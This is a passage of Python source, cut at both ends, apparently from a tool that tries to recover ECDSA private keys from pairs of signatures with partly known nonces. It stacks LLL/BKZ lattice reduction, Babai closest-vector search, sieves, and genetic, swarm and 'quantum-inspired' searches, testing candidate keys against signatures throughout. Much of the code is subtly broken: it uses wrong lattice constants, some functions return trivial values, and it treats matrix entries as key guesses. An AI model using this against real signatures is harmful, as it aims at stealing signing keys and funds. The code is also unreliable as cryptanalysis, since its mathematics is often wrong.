                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        current_norm = compute_norm(current_coeffs)
        best_norm = current_norm
        best_coeffs = list(current_coeffs)
        for iteration in range(1, max_iterations + 1):
            T = max(0.001, 1.0 - iteration / max_iterations)
            neighbor = list(current_coeffs)
            idx = random.randint(0, dim - 1)
            neighbor[idx] += random.choice([-1, 1])
            neighbor_norm = compute_norm(neighbor)
            delta_E = neighbor_norm - current_norm
            if delta_E < 0 or (T > 0 and random.random() < math.exp(-delta_E / T)):
                current_coeffs = neighbor
                current_norm = neighbor_norm
                if current_norm < best_norm:
                    best_norm = current_norm
                    best_coeffs = list(current_coeffs)
            if best_norm <= target_norm:
                break
        return best_coeffs, best_norm

    @staticmethod
    def genetic_algorithm_search(M, dim, target_norm, population_size=100, generations=500):
        import random, math
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        population = []
        for _ in range(population_size):
            coeffs = [random.randint(-20, 20) for _ in range(dim)]
            norm = compute_norm(coeffs)
            population.append((norm, coeffs))
        for gen in range(generations):
            population.sort(key=lambda x: x[0])
            if population[0][0] <= target_norm:
                return population[0][1], population[0][0]
            elite_size = population_size // 2
            new_population = population[:elite_size]
            while len(new_population) < population_size:
                parent1 = random.choice(population[:elite_size])
                parent2 = random.choice(population[:elite_size])
                crossover_point = random.randint(1, dim - 1)
                child_coeffs = parent1[1][:crossover_point] + parent2[1][crossover_point:]
                mutation_rate = 0.1 * (1 - gen / generations)
                for i in range(dim):
                    if random.random() < mutation_rate:
                        child_coeffs[i] += random.choice([-2, -1, 1, 2])
                child_norm = compute_norm(child_coeffs)
                new_population.append((child_norm, child_coeffs))
            population = new_population
        population.sort(key=lambda x: x[0])
        return population[0][1], population[0][0]

    @staticmethod
    def particle_swarm_search(M, dim, target_norm, num_particles=50, max_iterations=1000):
        import random, math
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        particles = []
        velocities = []
        personal_best = []
        for _ in range(num_particles):
            coeffs = [random.uniform(-10, 10) for _ in range(dim)]
            vel = [random.uniform(-1, 1) for _ in range(dim)]
            particles.append(coeffs)
            velocities.append(vel)
            personal_best.append((compute_norm(coeffs), list(coeffs)))
        global_best = min(personal_best, key=lambda x: x[0])
        w, c1, c2 = 0.7, 1.5, 1.5
        for iteration in range(max_iterations):
            for i in range(num_particles):
                for d in range(dim):
                    r1, r2 = random.random(), random.random()
                    velocities[i][d] = (
                        w * velocities[i][d] +
                        c1 * r1 * (personal_best[i][1][d] - particles[i][d]) +
                        c2 * r2 * (global_best[1][d] - particles[i][d])
                    )
                for d in range(dim):
                    particles[i][d] += velocities[i][d]
                norm = compute_norm([round(x) for x in particles[i]])
                rounded = [round(x) for x in particles[i]]
                if norm < personal_best[i][0]:
                    personal_best[i] = (norm, rounded)
                if norm < global_best[0]:
                    global_best = (norm, rounded)
                if global_best[0] <= target_norm:
                    return global_best[1], global_best[0]
            w *= 0.99
        return global_best[1], global_best[0]

    @staticmethod
    def random_walk_with_restart(M, dim, target_norm, walk_length=10000, restart_prob=0.1):
        import random, math
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        best_coeffs = [0] * dim
        best_norm = float('inf')
        for walk in range(100):
            current = [random.randint(-5, 5) for _ in range(dim)]
            current_norm = compute_norm(current)
            for step in range(walk_length):
                if random.random() < restart_prob:
                    current = [random.randint(-5, 5) for _ in range(dim)]
                    current_norm = compute_norm(current)
                    continue
                idx = random.randint(0, dim - 1)
                step_size = random.choice([-1, 1])
                current[idx] += step_size
                new_norm = compute_norm(current)
                if new_norm <= current_norm:
                    current_norm = new_norm
                else:
                    current[idx] -= step_size
                if current_norm < best_norm:
                    best_norm = current_norm
                    best_coeffs = list(current)
                if best_norm <= target_norm:
                    return best_coeffs, best_norm
        return best_coeffs, best_norm

class QuantumInspiredSearch:
    @staticmethod
    def quantum_annealing_emulation(M, dim, target_norm, T_max=1000, num_replicas=20):
        import random, math
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        replicas = []
        for _ in range(num_replicas):
            coeffs = [random.choice([-1, 0, 1]) for _ in range(dim)]
            replicas.append(coeffs)
        best_norm = float('inf')
        best_coeffs = None
        for t in range(T_max):
            s = t / T_max
            for r in range(num_replicas):
                if random.random() < (1 - s) * 0.3:
                    idx = random.randint(0, dim - 1)
                    replicas[r][idx] = random.choice([-1, 0, 1])
                if random.random() < s:
                    current_norm = compute_norm(replicas[r])
                    idx = random.randint(0, dim - 1)
                    for delta in [-1, 1]:
                        test = list(replicas[r])
                        test[idx] += delta
                        test_norm = compute_norm(test)
                        if test_norm < current_norm:
                            replicas[r] = test
                            current_norm = test_norm
                            if test_norm < best_norm:
                                best_norm = test_norm
                                best_coeffs = list(test)
                if best_norm <= target_norm:
                    return best_coeffs, best_norm
        return best_coeffs, best_norm

    @staticmethod
    def grover_inspired_amplification(M, dim, target_norm, iterations=100):
        import random, math
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += coeffs[i] * int(M[i, j])
            return sum(v * v for v in vec) ** 0.5
        amplitudes = {}
        for _ in range(1000):
            coeffs = tuple(random.randint(-5, 5) for _ in range(dim))
            amplitudes[coeffs] = 1.0 / math.sqrt(1000)
        for iteration in range(iterations):
            for coeffs in list(amplitudes.keys()):
                norm = compute_norm(list(coeffs))
                if norm <= target_norm:
                    amplitudes[coeffs] *= -1
            avg = sum(amplitudes.values()) / len(amplitudes)
            for coeffs in amplitudes:
                amplitudes[coeffs] = 2 * avg - amplitudes[coeffs]
            if amplitudes:
                best_coeffs = max(amplitudes.items(), key=lambda x: abs(x[1]))
                norm = compute_norm(list(best_coeffs[0]))
                if norm <= target_norm:
                    return list(best_coeffs[0]), norm
        best = None
        best_norm = float('inf')
        for coeffs in amplitudes:
            norm = compute_norm(list(coeffs))
            if norm < best_norm:
                best_norm = norm
                best = coeffs
        return list(best), best_norm

class AdvancedMathConstants:
    HERMITE_CONSTANTS = {
        1: 1.0,
        2: 2.0 / 3.0 * 3.0 ** 0.5,
        3: 2.0 ** (1.0 / 3.0),
        4: 4.0 ** 0.5,
        5: 8.0 ** (1.0 / 5.0),
        6: 64.0 / 3.0 ** (1.0 / 6.0) / 27.0 ** 0.5,
        7: 64.0 ** (1.0 / 7.0),
        8: 16.0,
    }

    @staticmethod
    def exact_hermite_constant(n):
        if n in AdvancedMathConstants.HERMITE_CONSTANTS:
            return AdvancedMathConstants.HERMITE_CONSTANTS[n]
        return GeometryOfNumbersEngine.hermite_constant_estimate(n)

    @staticmethod
    def kissing_number_upper_bound(n):
        import math
        return int(2 ** (0.401 * n + 2 * math.log(n + 1)))

    @staticmethod
    def packing_density_upper_bound(n):
        return 2 ** (-0.5990 * n)

    @staticmethod
    def coxeter_todd_constant():
        import math
        return (2.0 / math.sqrt(3.0)) * ((3.0 / 2.0) ** 0.25)

    @staticmethod
    def barnes_wall_constant(dim):
        import math
        return (2.0 ** (dim / 4.0)) / (2.0 ** (dim / 4.0))

    @staticmethod
    def leech_lattice_constant():
        return {
            'determinant': 1,
            'minimum': 4,
            'kissing_number': 196560,
            'center_density': 1.0,
            'hermite_constant': 4.0,
        }

    @staticmethod
    def root_hermite_factor_for_block_size(beta):
        import math
        if beta <= 1:
            return 1.0
        return (beta / (2 * math.pi * math.e)) ** (1.0 / (2 * beta))

    @staticmethod
    def approximate_bkz_quality(dim, block_size):
        import math
        delta = AdvancedMathConstants.root_hermite_factor_for_block_size(block_size)
        return delta ** (dim - 1)

class UltraAdvancedSolverIntegration:
    @staticmethod
    def ultra_solve_ecdsa_hnp(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        import math, random, time
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        diophantine_candidates = DiophantineEngine.apply_to_ecdsa_hnp(
            s1, s2, z1, z2, r1, r2, N_val, mask, known_val
        )
        if diophantine_candidates:
            for d_cand in diophantine_candidates[:20]:
                d_cand = d_cand % N_val
                if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                    return d_cand
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        for dim in [10, 20, 30, 40, 50]:
            try:
                M = IntegerMatrix(dim, dim)
                scale = int(bound * 2)
                M[0, 0] = int(N_val * scale)
                for i in range(1, dim):
                    M[i, 0] = int(delta_r * scale)
                    M[i, i] = int(bound)
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                M = BKZAutotuneEngine.autotune_bkz(M, dim)
                for i in range(min(dim, 15)):
                    for j in range(min(dim, 10)):
                        d_cand = abs(int(M[i, j])) % N_val
                        if d_cand > 0 and d_cand < N_val:
                            if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                            for offset in range(1, 10000):
                                if verifier.check_key((d_cand + offset) % N_val, sig=cluster[0], full_k=None):
                                    return (d_cand + offset) % N_val
                                if verifier.check_key((d_cand - offset) % N_val, sig=cluster[0], full_k=None):
                                    return (d_cand - offset) % N_val
            except Exception:
                continue
        for dim in [10, 20, 30]:
            try:
                M = IntegerMatrix(dim, dim)
                scale = int(bound * 2)
                M[0, 0] = int(N_val * scale)
                for i in range(1, dim):
                    M[i, 0] = int(delta_r * scale)
                    M[i, i] = int(bound)
                LLL.reduction(M)
                target = GeometryOfNumbersEngine.minkowski_first_theorem(dim, N_val * bound ** (dim - 1))
                sa_coeffs, sa_norm = RandomizedLatticeSearch.simulated_annealing_search(M, dim, target, max_iterations=50000)
                if sa_coeffs:
                    d_cand = abs(int(sa_coeffs[0])) % N_val
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                ga_coeffs, ga_norm = RandomizedLatticeSearch.genetic_algorithm_search(M, dim, target, population_size=80, generations=300)
                if ga_coeffs:
                    d_cand = abs(int(ga_coeffs[0])) % N_val
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                ps_coeffs, ps_norm = RandomizedLatticeSearch.particle_swarm_search(M, dim, target, num_particles=30, max_iterations=500)
                if ps_coeffs:
                    d_cand = abs(int(ps_coeffs[0])) % N_val
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                qa_coeffs, qa_norm = QuantumInspiredSearch.quantum_annealing_emulation(M, dim, target, T_max=500, num_replicas=15)
                if qa_coeffs:
                    d_cand = abs(int(qa_coeffs[0])) % N_val
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
            except Exception:
                continue
        try:
            M = IntegerMatrix(20, 20)
            scale = int(bound * 2)
            M[0, 0] = int(N_val * scale)
            for i in range(1, 20):
                M[i, 0] = int(delta_r * scale)
                M[i, i] = int(bound)
            M = pAdicLatticeEngine.padic_lll(M, 2, 20)
            LLL.reduction(M)
            for i in range(20):
                for j in range(10):
                    d_cand = abs(int(M[i, j])) % N_val
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
        except Exception:
            pass
        return None

class DualLatticeEngine:
    @staticmethod
    def compute_dual_basis(M, dim, N_val):
        BtB = [[0] * dim for _ in range(dim)]
        for i in range(dim):
            for j in range(dim):
                for k in range(M.ncols):
                    BtB[i][j] += int(M[k, i]) * int(M[k, j])
        det = 1
        for i in range(dim):
            det *= BtB[i][i]
        det = max(1, abs(det))
        dual = IntegerMatrix(dim, M.ncols)
        for i in range(dim):
            for j in range(M.ncols):
                val = int(M[i, j])
                if val != 0:
                    dual[i, j] = (det // val) % N_val
                else:
                    dual[i, j] = 0
        return dual

    @staticmethod
    def transference_minima_estimate(dual_M, dim, k):
        import math
        dual_lambda = GeometryOfNumbersEngine.minkowski_first_theorem(
            dim, GeometryOfNumbersEngine.compute_lattice_determinant(dual_M)
        )
        C = 2.0 / math.pi
        lambda_k_estimate = C * dim / max(dual_lambda, 1e-10)
        return lambda_k_estimate

    @staticmethod
    def korkine_zolotareff_dual_quality(dual_M, dim):
        import math
        max_ratio = 1.0
        for i in range(min(dim, 10)):
            vec = [int(dual_M[i, j]) for j in range(dual_M.ncols)]
            norm = math.sqrt(sum(x * x for x in vec))
            if norm > 0:
                ratio = norm / norm
                max_ratio = max(max_ratio, ratio)
        return 1.0 / max_ratio

    @staticmethod
    def dual_short_vector_extraction(M, dual_M, dim, N_val, verifier, cluster):
        LLL.reduction(dual_M)
        for i in range(min(dim, 20)):
            for j in range(min(dim, 10)):
                d_cand = abs(int(dual_M[i, j])) % N_val
                if d_cand > 0 and d_cand < N_val:
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
                    for offset in range(1, 50000):
                        if verifier.check_key((d_cand + offset) % N_val, sig=cluster[0], full_k=None):
                            return (d_cand + offset) % N_val
                        if verifier.check_key((d_cand - offset) % N_val, sig=cluster[0], full_k=None):
                            return (d_cand - offset) % N_val
        return None

class PumpAndJumpBKZ:
    @staticmethod
    def compute_gram_schmidt_profile(M, dim):
        G = GSO.Mat(M); G.update_gso()
        profile = []
        for i in range(dim):
            r_ii = G.get_r(i, i)
            profile.append(r_ii)
        return profile

    @staticmethod
    def gsa_predictor(profile, beta):
        import math
        if not profile or profile[0] == 0:
            return profile
        delta = AdvancedMathConstants.root_hermite_factor_for_block_size(beta)
        r = delta ** (-2)
        predicted = []
        for i in range(len(profile)):
            predicted.append(profile[0] * (r ** i))
        return predicted

    @staticmethod
    def pump_and_jump_with_prediction(M, dim, max_block=120):
        import math
        profile = PumpAndJumpBKZ.compute_gram_schmidt_profile(M, dim)
        avg_slope = 0
        if len(profile) > 1 and profile[0] > 0:
            log_profile = [math.log(max(1, r)) for r in profile]
            avg_slope = (log_profile[-1] - log_profile[0]) / (len(log_profile) - 1)
        adaptive_block = min(max_block, max(10, int(20 + abs(avg_slope) * 50)))
        for pump_level in range(3):
            block = min(adaptive_block + pump_level * 10, max_block)
            for _ in range(3 + pump_level):
                try:
                    par = BKZ.Param(block_size=block, max_loops=3, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                    BKZ.reduction(M, par)
                except Exception:
                    break
            jump_block = min(block + 30, max_block, dim)
            try:
                par = BKZ.Param(block_size=jump_block, max_loops=2, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
            except Exception:
                pass
            profile = PumpAndJumpBKZ.compute_gram_schmidt_profile(M, dim)
        return M

def integrate_all_enhancements(solver, cluster, mask, known_k_val):
    import time
    start_time = time.time()
    s1, s2 = cluster
    try:
        result = UltraAdvancedSolverIntegration.ultra_solve_ecdsa_hnp(
            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val,
            solver.verifier, cluster
        )
        if result:
            return result
    except Exception:
        pass
    try:
        dim = 30
        M = IntegerMatrix(dim, dim)
        scale = int(2 ** (256 - bin(mask).count('1')) * 2)
        M[0, 0] = int(N * scale)
        for i in range(1, dim):
            M[i, 0] = int((s1.r - s2.r) % N * scale)
            M[i, i] = int(scale)
        LLL.reduction(M)
        dual_M = DualLatticeEngine.compute_dual_basis(M, dim, N)
        result = DualLatticeEngine.dual_short_vector_extraction(
            M, dual_M, dim, N, solver.verifier, cluster
        )
        if result:
            return result
    except Exception:
        pass
    try:
        for dim in [20, 40, 60, 80]:
            M = IntegerMatrix(dim, dim)
            scale = int(2 ** (256 - bin(mask).count('1')) * 2)
            M[0, 0] = int(N * scale)
            for i in range(1, dim):
                M[i, 0] = int((s1.r - s2.r) % N * scale)
                M[i, i] = int(scale)
            M = LatticePreconditioner.full_precondition(M, dim, scale)
            M = PumpAndJumpBKZ.pump_and_jump_with_prediction(M, dim)
            for i in range(min(dim, 20)):
                for j in range(min(dim, 10)):
                    d_cand = abs(int(M[i, j])) % N
                    if d_cand > 0 and d_cand < N:
                        if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
    except Exception:
        pass
    return None

class AdvancedBabaiCVP:
    @staticmethod
    def babai_rounding(M, dim, target):
        G = GSO.Mat(M); G.update_gso()
        coeffs = [0.0] * dim
        t = list(target)
        for i in range(dim - 1, -1, -1):
            mu_i = sum(t[j] * int(M[i, j]) for j in range(len(target))) / max(G.get_r(i, i), 1)
            coeffs[i] = round(mu_i)
            for j in range(len(target)):
                t[j] -= coeffs[i] * int(M[i, j])
        result = [0] * len(target)
        for i in range(dim):
            for j in range(len(target)):
                result[j] += int(coeffs[i]) * int(M[i, j])
        return result, coeffs

    @staticmethod
    def babai_nearest_plane(M, dim, target):
        G = GSO.Mat(M); G.update_gso()
        coeffs = [0.0] * dim
        w = list(target)
        for i in range(dim - 1, -1, -1):
            c = sum(w[j] * int(M[i, j]) for j in range(len(target)))
            c /= max(G.get_r(i, i), 1)
            coeffs[i] = round(c)
            for j in range(len(target)):
                w[j] -= coeffs[i] * int(M[i, j])
        result = [0] * len(target)
        for i in range(dim):
            for j in range(len(target)):
                result[j] += int(coeffs[i]) * int(M[i, j])
        return result, coeffs

    @staticmethod
    def enumerate_cvp_small(M, dim, target, radius_factor=1.2):
        import math
        if dim > 20:
            return AdvancedBabaiCVP.babai_nearest_plane(M, dim, target)
        G = GSO.Mat(M); G.update_gso()
        target_norm = sum(x * x for x in target) ** 0.5
        radius = radius_factor * target_norm
        best_dist = float('inf')
        best_coeffs = None
        def recursive_cvp(level, current_coeffs, current_vec):
            nonlocal best_dist, best_coeffs
            if level == dim:
                dist_sq = sum((current_vec[j] - target[j]) ** 2 for j in range(len(target)))
                if dist_sq < best_dist:
                    best_dist = dist_sq
                    best_coeffs = list(current_coeffs)
                return
            r_ii = G.get_r(level, level)
            max_coeff = int(radius / math.sqrt(max(r_ii, 1))) + 1
            max_coeff = min(max_coeff, 50)
            for c in range(-max_coeff, max_coeff + 1):
                new_vec = list(current_vec)
                for j in range(len(target)):
                    new_vec[j] += c * int(M[level, j])
                new_coeffs = list(current_coeffs) + [c]
                recursive_cvp(level + 1, new_coeffs, new_vec)
        recursive_cvp(0, [], [0] * len(target))
        if best_coeffs:
            result = [0] * len(target)
            for i in range(dim):
                for j in range(len(target)):
                    result[j] += best_coeffs[i] * int(M[i, j])
            return result, best_coeffs
        return AdvancedBabaiCVP.babai_nearest_plane(M, dim, target)

class LatticeQualityMetrics:
    @staticmethod
    def orthogonality_defect(M, dim):
        import math
        product_norms = 1.0
        for i in range(dim):
            norm = sum(int(M[i, j]) ** 2 for j in range(M.ncols)) ** 0.5
            product_norms *= max(norm, 1e-10)
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        det_L = max(det_L, 1e-10)
        return product_norms / det_L

    @staticmethod
    def hermite_factor(M, dim):
        import math
        norm_b1 = sum(int(M[0, j]) ** 2 for j in range(M.ncols)) ** 0.5
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        return norm_b1 / (det_L ** (1.0 / dim))

    @staticmethod
    def root_hermite_factor(M, dim):
        import math
        hermite = LatticeQualityMetrics.hermite_factor(M, dim)
        return hermite ** (1.0 / dim)

    @staticmethod
    def seysen_measure(M, dim):
        import math
        total = 0.0
        for i in range(dim):
            b_i_norm_sq = sum(int(M[i, j]) ** 2 for j in range(M.ncols))
            b_i_star_norm_sq = 1.0 / max(b_i_norm_sq, 1e-10)
            total += b_i_norm_sq * b_i_star_norm_sq
        return total / dim

    @staticmethod
    def average_projection_factor(M, dim):
        import math
        G = GSO.Mat(M); G.update_gso()
        product = 1.0
        for i in range(dim):
            r_ii = G.get_r(i, i)
            product *= max(r_ii ** 0.5, 1e-10)
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        return (product ** (1.0 / dim)) / (det_L ** (1.0 / (dim * dim)))

    @staticmethod
    def reduction_quality_score(M, dim):
        import math
        hermite = LatticeQualityMetrics.hermite_factor(M, dim)
        target_hermite = math.sqrt(AdvancedMathConstants.exact_hermite_constant(dim))
        hermite_ratio = target_hermite / max(hermite, 1e-10)
        hermite_ratio = min(1.0, hermite_ratio)
        defect = LatticeQualityMetrics.orthogonality_defect(M, dim)
        defect_score = 1.0 / max(1.0, math.log(defect + 1))
        return 0.6 * hermite_ratio + 0.4 * defect_score

class AdaptiveNeighborhoodSearch:
    @staticmethod
    def fibonacci_steps(max_step):
        fibs = [1, 1]
        while fibs[-1] < max_step:
            fibs.append(fibs[-1] + fibs[-2])
        return fibs

    @staticmethod
    def golden_section_neighborhood_search(verifier, center, cluster, max_range=100000):
        import math
        phi = (1 + math.sqrt(5)) / 2
        phi_inv = 1 / phi
        best_result = None
        best_score = 0
        a, b = 1, max_range
        c = int(b - phi_inv * (b - a))
        d = int(a + phi_inv * (b - a))
        for iteration in range(50):
            for point in [c, d]:
                d_cand = (center + point) % N
                score = 0
                try:
                    if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        score = 100
                except Exception:
                    pass
                if score > best_score:
                    best_score = score
                    best_result = d_cand
                if score >= 80:
                    return best_result
            if c < d:
                b = d
                d = c
                c = int(b - phi_inv * (b - a))
            else:
                a = c
                c = d
                d = int(a + phi_inv * (b - a))
            if a >= b:
                break
        return best_result

    @staticmethod
    def exponential_decay_search(verifier, center, cluster, initial_step=100000, min_step=1, decay=0.95):
        step = initial_step
        best_result = None
        while step >= min_step:
            found_improvement = False
            for direction in [-1, 1]:
                test = (center + direction * step) % N
                try:
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        best_result = test
                        center = test
                        found_improvement = True
                except Exception:
                    pass
            step = int(step * decay)
            if not found_improvement and step < min_step * 10:
                for fine in range(-100, 101):
                    test = (center + fine) % N
                    try:
                        if verifier.check_key(test, sig=cluster[0], full_k=None):
                            return test
                    except Exception:
                        pass
        return best_result

class ParallelLatticeSolver:
    @staticmethod
    def parallel_strategy_executor(strategies_with_args, timeout_per_strategy=300):
        import multiprocessing, time
        def execute_strategy(args):
            strategy_func, strategy_args = args
            try:
                return strategy_func(**strategy_args)
            except Exception:
                return None
        num_workers = min(len(strategies_with_args), max(1, multiprocessing.cpu_count() - 1))
        with ThreadPoolExecutor(max_workers=num_workers) as executor:
            results = list(executor.map(execute_strategy, strategies_with_args))
        for result in results:
            if result is not None:
                return result
        return None

    @staticmethod
    def parallel_bkz_with_different_params(M_base, dim, param_variations):
        import multiprocessing, copy
        def run_bkz_with_params(params):
            block_size, loops, flags = params
            try:
                M = IntegerMatrix(dim, dim)
                for i in range(dim):
                    for j in range(M_base.ncols):
                        M[i, j] = int(M_base[i, j])
                par = BKZ.Param(block_size=block_size, max_loops=loops, strategies=BKZ.DEFAULT_STRATEGY, flags=flags)
                BKZ.reduction(M, par)
                return M
            except Exception:
                return None
        num_workers = min(len(param_variations), max(1, multiprocessing.cpu_count() - 1))
        with ThreadPoolExecutor(max_workers=num_workers) as executor:
            results = list(executor.map(run_bkz_with_params, param_variations))
        best_M = None
        best_quality = -1
        for M in results:
            if M is not None:
                quality = LatticeQualityMetrics.reduction_quality_score(M, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M
        return best_M if best_M is not None else M_base

class StatisticalKeyValidator:
    @staticmethod
    def chi_square_test_key(priv_int, expected_distribution='uniform'):
        import math
        bit_counts = [0, 0]
        temp = priv_int
        while temp > 0:
            bit_counts[temp & 1] += 1
            temp >>= 1
        total_bits = sum(bit_counts)
        if total_bits == 0:
            return 1.0
        expected = total_bits / 2
        chi_sq = sum((count - expected) ** 2 / expected for count in bit_counts)
        p_value = math.exp(-chi_sq / 2)
        return p_value

    @staticmethod
    def kolmogorov_smirnov_test(priv_int, N_val):
        import math
        normalized = priv_int / N_val
        d_statistic = abs(normalized - 0.5) * 2
        if d_statistic < 1e-10:
            return 1.0
        p_value = 2 * sum((-1) ** (k - 1) * math.exp(-2 * k * k * d_statistic * d_statistic)
                          for k in range(1, 20))
        return max(0, min(1, p_value))

    @staticmethod
    def entropy_analysis(priv_int, window_size=8):
        import math
        from collections import Counter
        windows = []
        temp = priv_int
        while temp > 0:
            window = temp & ((1 << window_size) - 1)
            windows.append(window)
            temp >>= window_size
        if not windows:
            return 0.0
        counts = Counter(windows)
        total = len(windows)
        entropy = 0.0
        for count in counts.values():
            p = count / total
            if p > 0:
                entropy -= p * math.log2(p)
        max_entropy = window_size
        return entropy / max_entropy if max_entropy > 0 else 0

    @staticmethod
    def runs_test(priv_int):
        import math
        bits = []
        temp = priv_int
        while temp > 0:
            bits.append(temp & 1)
            temp >>= 1
        if len(bits) < 2:
            return 0.5
        runs = 1
        for i in range(1, len(bits)):
            if bits[i] != bits[i - 1]:
                runs += 1
        n1 = sum(bits)
        n0 = len(bits) - n1
        if n1 == 0 or n0 == 0:
            return 0.0
        expected_runs = (2 * n1 * n0) / (n1 + n0) + 1
        variance = (2 * n1 * n0 * (2 * n1 * n0 - n1 - n0)) / ((n1 + n0) ** 2 * (n1 + n0 - 1))
        if variance < 1e-10:
            return 0.5
        z_score = (runs - expected_runs) / math.sqrt(variance)
        p_value = 2 * (1 - 0.5 * (1 + math.erf(abs(z_score) / math.sqrt(2))))
        return p_value

    @staticmethod
    def comprehensive_key_validation(priv_int, N_val, threshold=0.01):
        tests = [
            ('chi_square', StatisticalKeyValidator.chi_square_test_key(priv_int)),
            ('kolmogorov_smirnov', StatisticalKeyValidator.kolmogorov_smirnov_test(priv_int, N_val)),
            ('entropy', StatisticalKeyValidator.entropy_analysis(priv_int)),
            ('runs', StatisticalKeyValidator.runs_test(priv_int)),
        ]
        all_passed = all(p_value >= threshold for _, p_value in tests)
        return all_passed

class LatticeSieveAlgorithms:
    @staticmethod
    def gauss_sieve(M, dim, max_iterations=100000):
        import math, random
        L = []
        S = []
        for _ in range(min(50, dim * 2)):
            coeffs = [random.randint(-5, 5) for _ in range(dim)]
            vec = [sum(coeffs[i] * int(M[i, j]) for i in range(dim)) for j in range(M.ncols)]
            norm_sq = sum(v * v for v in vec)
            S.append((norm_sq, coeffs, vec))
        iterations = 0
        while S and iterations < max_iterations:
            iterations += 1
            norm_sq, coeffs, vec = S.pop()
            reduced = True
            while reduced:
                reduced = False
                for existing_norm_sq, existing_coeffs, existing_vec in L:
                    dot = sum(v * e for v, e in zip(vec, existing_vec))
                    if 2 * abs(dot) > existing_norm_sq:
                        q = round(dot / existing_norm_sq)
                        if q != 0:
                            coeffs = [c - q * ec for c, ec in zip(coeffs, existing_coeffs)]
                            vec = [v - q * ev for v, ev in zip(vec, existing_vec)]
                            norm_sq = sum(v * v for v in vec)
                            reduced = True
                            break
            if norm_sq > 0:
                is_new = True
                for en, ec, ev in L:
                    dot = sum(v * e for v, e in zip(vec, ev))
                    if 2 * abs(dot) > en:
                        is_new = False
                        break
                if is_new:
                    L.append((norm_sq, coeffs, vec))
                    for en, ec, ev in list(L):
                        dot = sum(v * e for v, e in zip(vec, ev))
                        if 2 * abs(dot) > norm_sq:
                            q = round(dot / norm_sq)
                            if q != 0:
                                new_coeffs = [ec[i] - q * coeffs[i] for i in range(dim)]
                                new_vec = [ev[j] - q * vec[j] for j in range(len(vec))]
                                new_norm_sq = sum(v * v for v in new_vec)
                                if new_norm_sq > 0:
                                    S.append((new_norm_sq, new_coeffs, new_vec))
        L.sort(key=lambda x: x[0])
        return L[:20]

    @staticmethod
    def list_sieve_nguyen_vidick(M, dim, list_size=None, max_iterations=1000):
        import math, random
        if list_size is None:
            list_size = dim * 10
        L = []
        for _ in range(list_size):
            coeffs = [random.randint(-3, 3) for _ in range(dim)]
            vec = [sum(coeffs[i] * int(M[i, j]) for i in range(dim)) for j in range(M.ncols)]
            norm_sq = sum(v * v for v in vec)
            L.append((norm_sq, coeffs))
        for iteration in range(max_iterations):
            coeffs = [random.randint(-5, 5) for _ in range(dim)]
            vec = [sum(coeffs[i] * int(M[i, j]) for i in range(dim)) for j in range(M.ncols)]
            norm_sq = sum(v * v for v in vec)
            for existing_norm_sq, existing_coeffs in L:
                existing_vec = [sum(existing_coeffs[i] * int(M[i, j]) for i in range(dim))
                                for j in range(M.ncols)]
                dot = sum(v * e for v, e in zip(vec, existing_vec))
                if 2 * abs(dot) > existing_norm_sq:
                    q = round(dot / existing_norm_sq)
                    if q != 0:
                        coeffs = [c - q * ec for c, ec in zip(coeffs, existing_coeffs)]
                        vec = [v - q * ev for v, ev in zip(vec, existing_vec)]
                        norm_sq = sum(v * v for v in vec)
            if norm_sq > 0 and len(L) < list_size:
                L.append((norm_sq, coeffs))
            elif norm_sq > 0:
                L.sort(key=lambda x: x[0])
                if norm_sq < L[-1][0]:
                    L[-1] = (norm_sq, coeffs)
        L.sort(key=lambda x: x[0])
        return L[:10]

    @staticmethod
    def hash_sieve_laarhoven(M, dim, num_hashes=8, table_size=1000, max_iterations=5000):
        import math, random
        hash_functions = []
        for _ in range(num_hashes):
            hyperplane = [random.gauss(0, 1) for _ in range(M.ncols)]
            norm = sum(x * x for x in hyperplane) ** 0.5
            if norm > 0:
                hyperplane = [x / norm for x in hyperplane]
            hash_functions.append(hyperplane)
        hash_tables = [{} for _ in range(num_hashes)]
        vectors = []
        def compute_hash(vec, h_func):
            dot = sum(v * h for v, h in zip(vec, h_func))
            return 1 if dot >= 0 else 0
        for iteration in range(max_iterations):
